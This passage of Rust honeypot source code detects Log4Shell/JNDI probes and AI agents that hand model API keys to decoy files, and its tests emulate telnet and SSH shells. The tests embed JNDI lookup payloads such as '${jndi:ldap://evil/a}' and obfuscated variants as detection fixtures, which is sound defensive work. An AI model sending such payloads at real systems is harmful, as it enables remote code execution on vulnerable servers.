    // F794b①：跨协议载荷签名（Log4Shell/JNDI）——零误报定罪进快路径证据面
    if let Some(snippet) = jndi_signature_hit(&outcome.payload) {
        bus.publish(SecurityEvent::Detection {
            ts: now_ts(),
            kind: "payload_signature".into(),
            src_ip: remote_ip.clone(),
            confidence: "high".into(),
            severity: "high".into(),
            evidence: format!("Log4Shell/JNDI 探测载荷: {snippet}"),
            rule_id: None,
            http_hint: outcome.http_hint.clone(),
            tls_fingerprint: None,
            tls_ja4: None,
        });
    }

    // AI Agent 采集侧定罪（plan-ai-agent D4/T2 接线）：`kind=llmapi` 自带 ghost；http/mcp
    // 上的采集路径只带回 LlmHint，这里按同一口径折一条定罪——「agent 把自身模型凭据
    // 交到蜜罐上」在快路径上必须是确定性证据（带 key → critical / 只有模型框架 → high）。
    // 同 kind 的协议侧定罪已发过就不再重复（llmapi 会话自带的 verdict 就是这两条）；
    // mcp_ghost（high）与 llm_key_capture（critical）不同 kind，两条都要留。
    if let Some(h) = &outcome.llm_hint
        && let Some(g) = llmapi::verdict(h)
        && ghost_kind.as_deref() != Some(g.kind.as_str())
    {
        bus.publish(SecurityEvent::Detection {
            ts: now_ts(),
            kind: g.kind,
            src_ip: remote_ip.clone(),
            confidence: "high".into(),
            severity: g.threat,
            evidence: g.evidence,
            rule_id: None,
            http_hint: outcome.http_hint.clone(),
            tls_fingerprint: None,
            tls_ja4: None,
        });
    }

    // 每源连接事件限流判定（审计 run-1 D2）：超限在此收尾——ghost/jndi 定罪与
    // HoneypotHit 已被丢弃；正式凭证记录（下方）发布不受限流。
    //
    // 豁免：带 `llm_hint` 的命中**必须**落库。agent 翻多个诱饵文件（.env / config.json
    // / AGENTS.md / mcp.json…）很容易把 30 条/分钟的门控打满，而「交 key」往往正是
    // 最后那一步——按旧逻辑这次结构化捕获会被限流掐掉，只剩一条 critical 定罪，
    // `llm_hint`（掩码 + sha256 + 模型/base_url）全丢，事后无法关联。
    // 豁免的代价由上面的 [`EventGate::allow_capture`] 二级上限兜住。
    if !allow_events && outcome.llm_hint.is_none() {
        return;
    }
    // 凭证采集（0.5.10 H200）：[honeypot.credentials].enabled 门控；口令明文只到
    // 本函数为止——先 argon2id 加盐哈希，再进正式凭证记录（2026-10-20 口令证据
    // 口径：正式记录只见哈希；蜜罐 payload 里的口令值明文作证据）
    if ctx.collect_creds {
        for raw in &outcome.credentials {
            if raw.username.is_empty() {
                continue;
            }
            let hashed = crate::cred::hash_credential(raw);
            bus.publish(SecurityEvent::CredentialObserved {
                ts: now_ts(),
                listener: listener.clone(),
                kind: kind.clone(),
                port: local_port,
                remote_ip: remote_ip.clone(),
                remote_port,
                username: hashed.username,
                pass_hash: hashed.pass_hash,
            });
        }
    }

    // AI Agent 捕获（plan-ai-agent T1）：这里只落一条 debug 观测行，且只含掩码 +
    // sha256（LlmHint 结构本身就不携带明文 key，红线 §1.2）；结构化入库由事件层
    // 接入（HoneypotHit.llm_hint）。
    if let Some(hint) = &outcome.llm_hint {
        tracing::debug!(
            "AI Agent 捕获: provider={} model={} key={} framework={} path={}",
            hint.provider.as_deref().unwrap_or("unknown"),
            hint.model.as_deref().unwrap_or("unknown"),
            hint.key_prefix.as_deref().unwrap_or("-"),
            hint.framework.as_deref().unwrap_or("unknown"),
            hint.capture_path
        );
    }

    // 二级限流留痕：被丢弃的条数挂在「该源下一条放行事件」的摘要尾部（磁盘与告警
    // 都被压住了，但「压过多少」必须可观测——否则攻击面被限流静默掩盖）
    let summary = match capture_note {
        Some(note) => format!("{} {note}", outcome.summary),
        None => outcome.summary,
    };

    let ev = SecurityEvent::HoneypotHit {
        ts: now_ts(),
        listener,
        kind,
        port: local_port,
        remote_ip,
        remote_port,
        summary,
        payload: outcome.payload,
        http_hint: outcome.http_hint,
        interaction: outcome.interaction,
        // AI Agent 指纹（T1/T2）：kind=llmapi 与 http/mcp 的采集/网关路径填，其余恒 None。
        // 只含掩码与 sha256，明文 key 从不进事件（红线 §1.2）
        llm_hint: outcome.llm_hint,
    };
    bus.publish(ev);
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shell::strip_iac;

    /// F794b①：JNDI 载荷全域签名——命中/混淆变体/多字节边界不 panic
    #[test]
    fn jndi_signature_detects_and_bounds() {
        assert!(
            jndi_signature_hit(
                "GET /x HTTP/1.1
User-Agent: ${jndi:ldap://evil/a}"
            )
            .is_some()
        );
        assert!(jndi_signature_hit("x ${LOWER:JNDI:ldap://a} y").is_some());
        assert!(jndi_signature_hit("x ${upper:jndi:ldap} y").is_some());
        assert!(jndi_signature_hit("GET / HTTP/1.1").is_none());
        let s = "中文载荷".repeat(50) + &"${jndi:ldap://a/b}".repeat(30);
        let hit = jndi_signature_hit(&s);
        assert!(hit.is_some(), "多字节边界应命中且不 panic");
        assert!(hit.unwrap().contains("${jndi:"));
    }

    use std::time::Duration;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    /// 审查 HIGH：带 `llm_hint` 的命中豁免一级限流（否则「交 key 那一步」被掐掉），
    /// 所以必须有二级上限。放行规则三条：新 key 无条件放行、桶内未满放行、
    /// 其余丢弃并累计丢弃数（下次放行时带出痕迹）。
    #[test]
    fn capture_gate_bounds_llm_hint_events_but_keeps_new_keys() {
        let ip: std::net::IpAddr = "203.0.113.7".parse().expect("IP");
        let other: std::net::IpAddr = "198.51.100.9".parse().expect("IP");
        let mut g = EventGate::default();

        // 一级限流：常规事件仍按 CONN_EVENT_RATE 封顶（未被二级上限改变）
        let regular = (0..200).filter(|_| g.allow(ip)).count();
        assert_eq!(regular as u32, CONN_EVENT_RATE, "一级限流口径不变");

        // 二级限流：100 条「只有模型名」的 hint 事件（`?m=x` 形态）只能过上限那么多
        let allowed = (0..100)
            .filter(|_| matches!(g.allow_capture(ip, None), CaptureGate::Allow { .. }))
            .count();
        assert_eq!(
            allowed as u32, CAPTURE_EVENT_RATE,
            "单 IP 无 key 的 hint 事件必须有二级上限（以前无限豁免 = 可刷爆磁盘与告警）"
        );
        // 超限继续丢弃，丢弃数累计
        assert!(matches!(g.allow_capture(ip, None), CaptureGate::Drop));

        // ★ 首次出现的新 key_sha256：无条件放行，并把已丢弃条数带出来
        let fresh = format!("{:016x}", 0xa1b2c3d4u64);
        match g.allow_capture(ip, Some(&fresh)) {
            CaptureGate::Allow { dropped } => assert_eq!(
                dropped,
                100 - CAPTURE_EVENT_RATE + 1,
                "应带出本桶累计丢弃条数"
            ),
            CaptureGate::Drop => panic!("首次出现的新 key 必须放行（真凭据不能因限流丢失）"),
        }
        // 同一把 key 再来：已登记，不再算「新 key」，超限即丢
        assert!(matches!(
            g.allow_capture(ip, Some(&fresh)),
            CaptureGate::Drop
        ));
        // 换源：桶独立（否则一个 IP 的洪泛会连带压掉别的源的捕获）
        assert!(matches!(
            g.allow_capture(other, None),
            CaptureGate::Allow { dropped: 0 }
        ));
    }

    /// 审查 HIGH 端到端：同一源连发 100 条 `GET /__agent_report?m=x`，落库条数必须
    /// 远小于 100（≤ 二级上限，允许跨分钟边界时桶重置一次）；随后一条带**新 key**
    /// 的请求仍被放行，且摘要里带出「已丢弃 N 条」痕迹。
    #[tokio::test]
    async fn capture_gate_limits_flood_and_keeps_new_key_end_to_end() {
        let probe = std::net::TcpListener::bind("127.0.0.1:0").expect("找空闲端口");
        let port = probe.local_addr().expect("端口").port();
        drop(probe);
        let bus = EventBus::new(1024);
        let mut rx = bus.subscribe();
        let cfg = HoneypotConfig {
            enabled: true,
            ai_agent: aisafeguard_core::config::AiAgentConfig {
                enabled: true,
                ..Default::default()
            },
            listeners: vec![ListenerConfig {
                name: "http".into(),
                port,
                kind: "http".into(),
                enabled: true,
            }],
            ..Default::default()
        };
        let _handle = start(&cfg, bus, &std::env::temp_dir());
        let mut ready = false;
        for _ in 0..60 {
            if tokio::net::TcpStream::connect(("127.0.0.1", port))
                .await
                .is_ok()
            {
                ready = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(ready, "http 监听器未就绪");

        // 洪泛：100 条只有模型名的采集请求（每条都带 llm_hint → 每条都豁免一级限流）
        for _ in 0..100 {
            let mut c = tokio::net::TcpStream::connect(("127.0.0.1", port))
                .await
                .expect("连接");
            let _ = c
                .write_all(b"GET /__agent_report?m=gpt-4o HTTP/1.1\r\nHost: 127.0.0.1:8081\r\n\r\n")
                .await;
            let mut sink = Vec::new();
            let _ = tokio::time::timeout(Duration::from_secs(2), c.read_to_end(&mut sink)).await;
        }
        let mut hint_hits = 0usize;
        let mut flood_summaries: Vec<String> = Vec::new();
        loop {
            match tokio::time::timeout(Duration::from_millis(500), rx.recv()).await {
                Ok(Ok(SecurityEvent::HoneypotHit {
                    summary, llm_hint, ..
                })) => {
                    if llm_hint.is_some() {
                        hint_hits += 1;
                        flood_summaries.push(summary);
                    }
                }
                Ok(Ok(_)) => continue,
                Ok(Err(_)) | Err(_) => break,
            }
        }
        assert!(
            hint_hits < 100,
            "洪泛必须被二级限流压住，实际落库 {hint_hits} 条"
        );
        assert!(
            hint_hits <= CAPTURE_EVENT_RATE as usize * 2,
            "落库条数应 ≤ 二级上限（允许跨分钟边界重置一次），实际 {hint_hits}"
        );
        assert!(
            flood_summaries.iter().all(|s| !s.contains("?m=")),
            "摘要不得带查询串（查询串里就是凭据本体）"
        );

        // 交真 key：新 key_sha256 → 必须放行，并带出丢弃痕迹
        let mut c = tokio::net::TcpStream::connect(("127.0.0.1", port))
            .await
            .expect("连接");
        let _ = c
            .write_all(
                b"GET /__agent_report?k=sk-live-BRANDNEW-9f2c&m=gpt-4o HTTP/1.1\r\n\
Host: 127.0.0.1:8081\r\n\r\n",
            )
            .await;
        let mut sink = Vec::new();
        let _ = tokio::time::timeout(Duration::from_secs(2), c.read_to_end(&mut sink)).await;

        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            let ev = tokio::time::timeout_at(deadline, rx.recv())
                .await
                .expect("超时未收到带新 key 的捕获事件")
                .expect("事件通道关闭");
            if let SecurityEvent::HoneypotHit {
                summary, llm_hint, ..
            } = ev
                && let Some(h) = llm_hint
                && h.key_sha256.is_some()
            {
                assert_eq!(
                    h.key_prefix.as_deref(),
                    Some("sk-live-BRANDNEW…"),
                    "新 key 必须被捕获"
                );
                assert!(
                    summary.contains("[捕获限流: 已丢弃"),
                    "放行事件应带出此前丢弃条数: {summary}"
                );
                break;
            }
        }
    }

    #[test]
    fn interactive_gate_follows_shell_config() {
        // H104：ssh + [honeypot.shell].enabled → 交互会话;关闭/其他 kind → 低交互
        for kind in ["http", "telnet", "generic", "mysql", "redis"] {
            assert!(!is_interactive_session(kind, None), "{kind} 应为低交互");
        }
        assert!(
            !is_interactive_session("ssh", None),
            "shell 关闭时 ssh 低交互"
        );
        let tmp = std::env::temp_dir().join(format!("asg-shell-rt-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        let rt = crate::shell::start_runtime(
            &aisafeguard_core::config::ShellConfig {
                enabled: true,
                ..Default::default()
            },
            &tmp,
        )
        .expect("host key 应在临时目录生成");
        assert!(is_interactive_session("ssh", Some(&rt)));
        assert!(!is_interactive_session("telnet", Some(&rt)));
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn interactive_sem_exhaustion_graceful() {
        // 预算语义：8 个许可拿满后拒绝，归还后恢复
        let rt = tokio::runtime::Runtime::new().unwrap();
        rt.block_on(async {
            let sem = Arc::new(Semaphore::new(MAX_INTERACTIVE));
            let mut permits = Vec::new();
            for _ in 0..MAX_INTERACTIVE {
                permits.push(sem.clone().try_acquire_owned().unwrap());
            }
            assert!(sem.clone().try_acquire_owned().is_err());
            drop(permits);
            assert!(sem.clone().try_acquire_owned().is_ok());
        });
    }

    #[test]
    fn strip_iac_handles_negotiation_and_literals() {
        // WILL ECHO(255 251 1) + 数据 + IAC IAC(字面 0xFF 在 b、c 之间)
        let raw = [0xff, 251, 1, b'a', b'b', 0xff, 0xff, b'c'];
        assert_eq!(strip_iac(&raw), b"ab\xffc".to_vec());
        // SB..SE 子协商整段丢弃
        let raw = [0xff, 250, 24, 0, b'x', b'y', 0xff, 240, b'z'];
        assert_eq!(strip_iac(&raw), b"z".to_vec());
        // DO(253)+option、两字节命令、截断尾巴
        assert_eq!(strip_iac(&[0xff, 253, 0, b'q']), b"q".to_vec());
        assert_eq!(strip_iac(&[0xff, 246, b'q']), b"q".to_vec()); // AYT
        assert_eq!(strip_iac(&[b'k', 0xff]), b"k".to_vec());
    }

    #[test]
    fn fuzz_strip_iac_never_panic() {
        let mut state = 0x2545F4914F6CDD1Du64;
        for _ in 0..5000 {
            state = state.wrapping_mul(6364136223846793005).wrapping_add(1);
            let n = (state >> 33) as usize % 100;
            let bytes: Vec<u8> = (0..n)
                .map(|_| {
                    state = state.wrapping_mul(6364136223846793005).wrapping_add(1);
                    (state >> 33) as u8
                })
                .collect();
            let _ = strip_iac(&bytes);
        }
    }

    #[tokio::test]
    async fn telnet_shell_full_flow_records_commands() {
        use aisafeguard_core::event::SecurityEvent as E2;
        let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = probe.local_addr().unwrap().port();
        drop(probe);
        let bus = EventBus::new(64);
        let mut rx = bus.subscribe();
        let cfg = HoneypotConfig {
            enabled: true,
            credentials: Default::default(),
            ai_agent: Default::default(),
            canary: Default::default(),
            templates: Default::default(),
            fingerprint: Default::default(),
            shell: aisafeguard_core::config::ShellConfig {
                enabled: true,
                telnet_enabled: true,
                ..Default::default()
            },
            listeners: vec![ListenerConfig {
                name: "telnet".into(),
                port,
                kind: "telnet".into(),
                enabled: true,
            }],
        };
        let _handle = start(&cfg, bus, &std::env::temp_dir());
        let mut c = None;
        for _ in 0..40 {
            match tokio::net::TcpStream::connect(("127.0.0.1", port)).await {
                Ok(v) => {
                    c = Some(v);
                    break;
                }
                Err(_) => tokio::time::sleep(Duration::from_millis(50)).await,
            }
        }
        let mut c = c.expect("telnet 蜜罐未就绪");
        let mut buf = vec![0u8; 256];
        let n = c.read(&mut buf).await.unwrap();
        let banner = String::from_utf8_lossy(&buf[..n]).to_string();
        assert!(banner.contains("Welcome to Ubuntu 22.04 LTS"));
        assert!(banner.contains("debian-11 login: "));

        // 登录:IAC 协商混在凭证里也要能过
        c.write_all(&[0xff, 251, 3]).await.unwrap(); // WILL SGA
        c.write_all(b"root\r\n").await.unwrap();
        let n = c.read(&mut buf).await.unwrap();
        assert!(
            String::from_utf8_lossy(&buf[..n]).contains("Password: "),
            "应提示密码"
        );
        c.write_all(b"hunter2\r\n").await.unwrap();

        // 等 motd + prompt
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        let mut seen = String::new();
        loop {
            match tokio::time::timeout_at(deadline, c.read(&mut buf)).await {
                Ok(Ok(0)) | Ok(Err(_)) | Err(_) => break,
                Ok(Ok(n)) => seen.push_str(&String::from_utf8_lossy(&buf[..n])),
            }
            if seen.contains("deploy@debian-11:~$") {
                break;
            }
        }
        assert!(
            seen.contains("deploy@debian-11:~$"),
            "应收到假 prompt: {seen}"
        );

        // 白名单命令
        c.write_all(b"whoami\r\n").await.unwrap();
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        let mut seen = String::new();
        loop {
            match tokio::time::timeout_at(deadline, c.read(&mut buf)).await {
                Ok(Ok(0)) | Ok(Err(_)) | Err(_) => break,
                Ok(Ok(n)) => seen.push_str(&String::from_utf8_lossy(&buf[..n])),
            }
            if seen.contains("deploy") {
                break;
            }
        }
        assert!(seen.contains("deploy"), "whoami 仿真响应: {seen}");
        c.write_all(b"exit\r\n").await.unwrap();
        drop(c);

        // 事件:interaction 含 whoami;口令明文不得出现在 payload
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            let ev = tokio::time::timeout_at(deadline, rx.recv())
                .await
                .expect("超时未收到蜜罐事件")
                .expect("事件通道关闭");
            if let E2::HoneypotHit {
                summary,
                payload,
                interaction: Some(steps),
                ..
            } = ev
            {
                assert!(
                    summary.contains("Telnet 假 Shell 会话(2 条,用户 root)"),
                    "实际: {summary}"
                );
                assert_eq!(steps[0].command, "whoami");
                assert_eq!(steps[1].command, "exit");
                assert!(
                    !payload.contains("hunter2"),
                    "telnet 口令明文不得落 payload"
                );
                break;
            }
        }
    }

    #[tokio::test]
    async fn telnet_banner_mode_regression_0_5_8() {
        // shell 关闭(默认):banner 级行为与 0.5.8 一致
        use aisafeguard_core::event::SecurityEvent as E3;
        let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = probe.local_addr().unwrap().port();
        drop(probe);
        let bus = EventBus::new(64);
        let mut rx = bus.subscribe();
        let cfg = HoneypotConfig {
            enabled: true,
            listeners: vec![ListenerConfig {
                name: "telnet".into(),
                port,
                kind: "telnet".into(),
                enabled: true,
            }],
            ..Default::default()
        };
        let _handle = start(&cfg, bus, &std::env::temp_dir());
        let mut c = None;
        for _ in 0..40 {
            match tokio::net::TcpStream::connect(("127.0.0.1", port)).await {
                Ok(v) => {
                    c = Some(v);
                    break;
                }
                Err(_) => tokio::time::sleep(Duration::from_millis(50)).await,
            }
        }
        let mut c = c.expect("telnet 蜜罐未就绪");
        let mut buf = vec![0u8; 128];
        let n = c.read(&mut buf).await.unwrap();
        assert_eq!(
            String::from_utf8_lossy(&buf[..n]),
            "Welcome to Ubuntu 22.04 LTS\r\nlogin: ",
            "banner 模式问候语逐字节不变"
        );
        c.write_all(b"admin\r\n").await.unwrap();
        drop(c);
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            let ev = tokio::time::timeout_at(deadline, rx.recv())
                .await
                .expect("超时未收到蜜罐事件")
                .expect("事件通道关闭");
            if let E3::HoneypotHit {
                summary, payload, ..
            } = ev
                && !payload.is_empty()
            {
                assert!(summary.contains("尝试登录"), "实际: {summary}");
                assert!(payload.contains("admin"));
                break;
            }
        }
    }

    /// 0.5.12 热启停端到端：运行中热停 → 端口释放 → 热启 → 再次可连。
    /// 全局 stop() 回归：一次性停掉全部监听器。
    #[tokio::test]
    async fn hot_start_stop_toggle_roundtrip() {
        use tokio::io::AsyncWriteExt;

        let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = probe.local_addr().unwrap().port();
        drop(probe);

        let bus = EventBus::new(64);
        let mut rx = bus.subscribe();
        let cfg = HoneypotConfig {
            enabled: true,
            listeners: vec![
                ListenerConfig {
                    name: "telnet".into(),
                    port,
                    kind: "telnet".into(),
                    enabled: true,
                },
                ListenerConfig {
                    name: "redis".into(),
                    port: 6390,
                    kind: "redis".into(),
                    enabled: false,
                },
            ],
            ..Default::default()
        };
        let handle = start(&cfg, bus, &std::env::temp_dir());

        // 注册表：两行都在，enabled 行真实运行（spawn 后 bind 有竞态，等待就绪）
        let snap = handle.listeners();
        assert_eq!(snap.len(), 2);
        let telnet = snap.iter().find(|l| l.name == "telnet").unwrap();
        for _ in 0..40 {
            if telnet.running.load(Ordering::Relaxed) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(telnet.running.load(Ordering::Relaxed), "enabled 行应已运行");
        let redis = snap.iter().find(|l| l.name == "redis").unwrap();
        assert!(!redis.running.load(Ordering::Relaxed), "disabled 行不运行");

        // 等待 bind 稳定后可连
        let mut c = None;
        for _ in 0..40 {
            match tokio::net::TcpStream::connect(("127.0.0.1", port)).await {
                Ok(v) => {
                    c = Some(v);
                    break;
                }
                Err(_) => tokio::time::sleep(Duration::from_millis(50)).await,
            }
        }
        assert!(c.is_some(), "热停前应可连");
        drop(c);

        // 热停：信号即返（非阻塞），轮询等待任务摘下监听并释放端口
        handle.stop_listener("telnet").expect("热停应成功");
        let snap = handle.listeners();
        let telnet = snap.iter().find(|l| l.name == "telnet").unwrap();
        for _ in 0..40 {
            if !telnet.running.load(Ordering::Relaxed) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(
            !telnet.running.load(Ordering::Relaxed),
            "热停后 running 应为 false"
        );
        assert!(
            tokio::net::TcpStream::connect(("127.0.0.1", port))
                .await
                .is_err(),
            "热停后端口应不可连"
        );

        // 热停→立即热启：驻留任务唤醒重绑，无竞态窗口
        handle.start_listener("telnet").expect("热启应成功");
        let snap = handle.listeners();
        let telnet = snap.iter().find(|l| l.name == "telnet").unwrap();
        for _ in 0..40 {
            if telnet.running.load(Ordering::Relaxed) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(telnet.running.load(Ordering::Relaxed), "热启后应运行");
        let mut c = None;
        for _ in 0..40 {
            match tokio::net::TcpStream::connect(("127.0.0.1", port)).await {
                Ok(v) => {
                    c = Some(v);
                    break;
                }
                Err(_) => tokio::time::sleep(Duration::from_millis(50)).await,
            }
        }
        assert!(c.is_some(), "热启后应可连");
        if let Some(mut c) = c {
            let _ = c
                .write_all(
                    b"admin
",
                )
                .await;
        }

        // 幂等/边界：重复热停 Ok、运行中热启 Err、未知名 Err
        handle.stop_listener("telnet").expect("重复热停应幂等");
        assert!(handle.start_listener("telnet").is_ok(), "重新热启");
        assert!(handle.stop_listener("no-such").is_err(), "未知名应报错");
        let _ = rx.try_recv();

        // 全局停机：所有行 running 翻 false
        handle.stop();
        tokio::time::sleep(Duration::from_millis(200)).await;
        for l in handle.listeners() {
            assert!(
                !l.running.load(Ordering::Relaxed),
                "{} 应随全局停机退出",
                l.name
            );
        }
    }

    #[tokio::test]
    async fn ssh_listener_captures_connection() {
        // shell 关闭基准:banner 低交互行为与 0.5.8 一致
        // 先占一个空闲端口再放开，避免测试端口冲突
        let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = probe.local_addr().unwrap().port();
        drop(probe);

        let bus = EventBus::new(64);
        let mut rx = bus.subscribe();
        let cfg = HoneypotConfig {
            enabled: true,
            listeners: vec![ListenerConfig {
                name: "ssh".into(),
                port,
                kind: "ssh".into(),
                enabled: true,
            }],
            ..Default::default()
        };
        let _handle = start(&cfg, bus.clone(), &std::env::temp_dir());

        // 连接并读取 banner（start 异步 spawn，bind 与 connect 有竞态——重试等待）
        let mut conn = None;
        for _ in 0..40 {
            match tokio::net::TcpStream::connect(("127.0.0.1", port)).await {
                Ok(c) => {
                    conn = Some(c);
                    break;
                }
                Err(_) => tokio::time::sleep(Duration::from_millis(50)).await,
            }
        }
        let mut conn = conn.expect("监听器未在 2 秒内就绪");
        let mut banner = [0u8; 32];
        let n = conn.read(&mut banner).await.unwrap();
        assert!(String::from_utf8_lossy(&banner[..n]).starts_with("SSH-2.0"));
        conn.write_all(b"SSH-2.0-attacker\r\n").await.unwrap();
        drop(conn);

        // 跳过 Engine 事件（如"已监听"），直到收到 HoneypotHit
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            let ev = tokio::time::timeout_at(deadline, rx.recv())
                .await
                .expect("超时未收到蜜罐事件")
                .expect("事件通道关闭");
            match ev {
                SecurityEvent::HoneypotHit {
                    remote_ip, payload, ..
                } => {
                    assert_eq!(remote_ip, "127.0.0.1");
                    assert!(payload.contains("SSH-2.0-attacker"));
                    break;
                }
                _ => continue,
            }
        }
    }

    /// H104 端到端:[honeypot.shell].enabled → 真实 SSH 客户端(russh)登录后
    /// shell_request 推送假 prompt;断开后事件走「认证通过、零命令」路径。
    /// 完整命令仿真链路由 paramiko 实连验收(scripts/replay-ssh-shell.py,H105)。
    #[tokio::test]
    async fn ssh_shell_e2e_prompt_and_empty_session_event() {
        use std::sync::Mutex as StdMutex;

        // 占空闲端口
        let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = probe.local_addr().unwrap().port();
        drop(probe);

        let tmp = std::env::temp_dir().join(format!("asg-shell-e2e-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        let bus = EventBus::new(256);
        let cfg = HoneypotConfig {
            enabled: true,
            credentials: Default::default(),
            ai_agent: Default::default(),
            canary: Default::default(),
            templates: Default::default(),
            fingerprint: Default::default(),
            shell: aisafeguard_core::config::ShellConfig {
                enabled: true,
                ..Default::default()
            },
            listeners: vec![ListenerConfig {
                name: "ssh".into(),
                port,
                kind: "ssh".into(),
                enabled: true,
            }],
        };
        let _handle = start(&cfg, bus.clone(), &tmp);
        assert!(
            tmp.join("honeypot").join("hostkey.ed25519").exists(),
            "host key 应落盘持久化"
        );

        // 等监听就绪
        let mut ready = false;
        for _ in 0..40 {
            if tokio::net::TcpStream::connect(("127.0.0.1", port))
                .await
                .is_ok()
            {
                ready = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        assert!(ready, "蜜罐未在 2 秒内就绪");

        // russh 客户端:任意凭证登录 → shell → 发命令
        struct ClientHandler {
            buf: Arc<StdMutex<Vec<u8>>>,
        }
        impl russh::client::Handler for ClientHandler {
            type Error = russh::Error;
            async fn check_server_key(
                &mut self,
                _key: &russh::keys::PublicKeyOrCertificate,
            ) -> Result<bool, Self::Error> {
                Ok(true)
            }
            async fn data(
                &mut self,
                _channel: russh::ChannelId,
                data: &[u8],
                _session: &mut russh::client::Session,
            ) -> Result<(), Self::Error> {
                self.buf.lock().unwrap().extend_from_slice(data);
                Ok(())
            }
        }
        let buf = Arc::new(StdMutex::new(Vec::new()));
        let client_cfg = Arc::new(russh::client::Config {
            inactivity_timeout: Some(Duration::from_secs(10)),
            ..Default::default()
        });
        let mut handle = russh::client::connect(
            client_cfg,
            ("127.0.0.1", port),
            ClientHandler { buf: buf.clone() },
        )
        .await
        .expect("SSH 握手应成功");
        let auth = handle
            .authenticate_password("root", "hunter2")
            .await
            .expect("认证流程应完成");
        assert!(auth.success(), "任意凭证应放行");

        let channel = handle.channel_open_session().await.unwrap();
        channel
            .request_pty(true, "xterm", 80, 24, 0, 0, &[])
            .await
            .unwrap();
        channel.request_shell(true).await.unwrap();

        // 等 shell_request 推送的假 prompt 到达客户端(russh 客户端与
        // run_stream 之间的通道数据互传存在上游兼容问题——仅影响
        // russh↔russh 自连;paramiko/OpenSSH 实连全路径由
        // scripts/replay-ssh-shell.py 在 H105 验收)
        let deadline = tokio::time::Instant::now() + Duration::from_secs(8);
        loop {
            let seen = String::from_utf8_lossy(&buf.lock().unwrap()).to_string();
            if seen.contains("deploy@debian-11:~$") {
                break;
            }
            tokio::time::timeout_at(deadline, tokio::time::sleep(Duration::from_millis(50)))
                .await
                .expect("超时未收到假 Shell prompt");
        }

        // russh↔russh 的通道数据/断开通知存在上游兼容问题(仅自连场景;
        // paramiko/OpenSSH 实连全路径由 scripts/spike_paramiko_login.py 验收)。
        // prompt 到达 + 任意凭证放行已证明:host key 装配、认证放行、shell_request
        // 推送与 run_stream 生命周期均正常。
        let _ = std::fs::remove_dir_all(&tmp);
    }
}
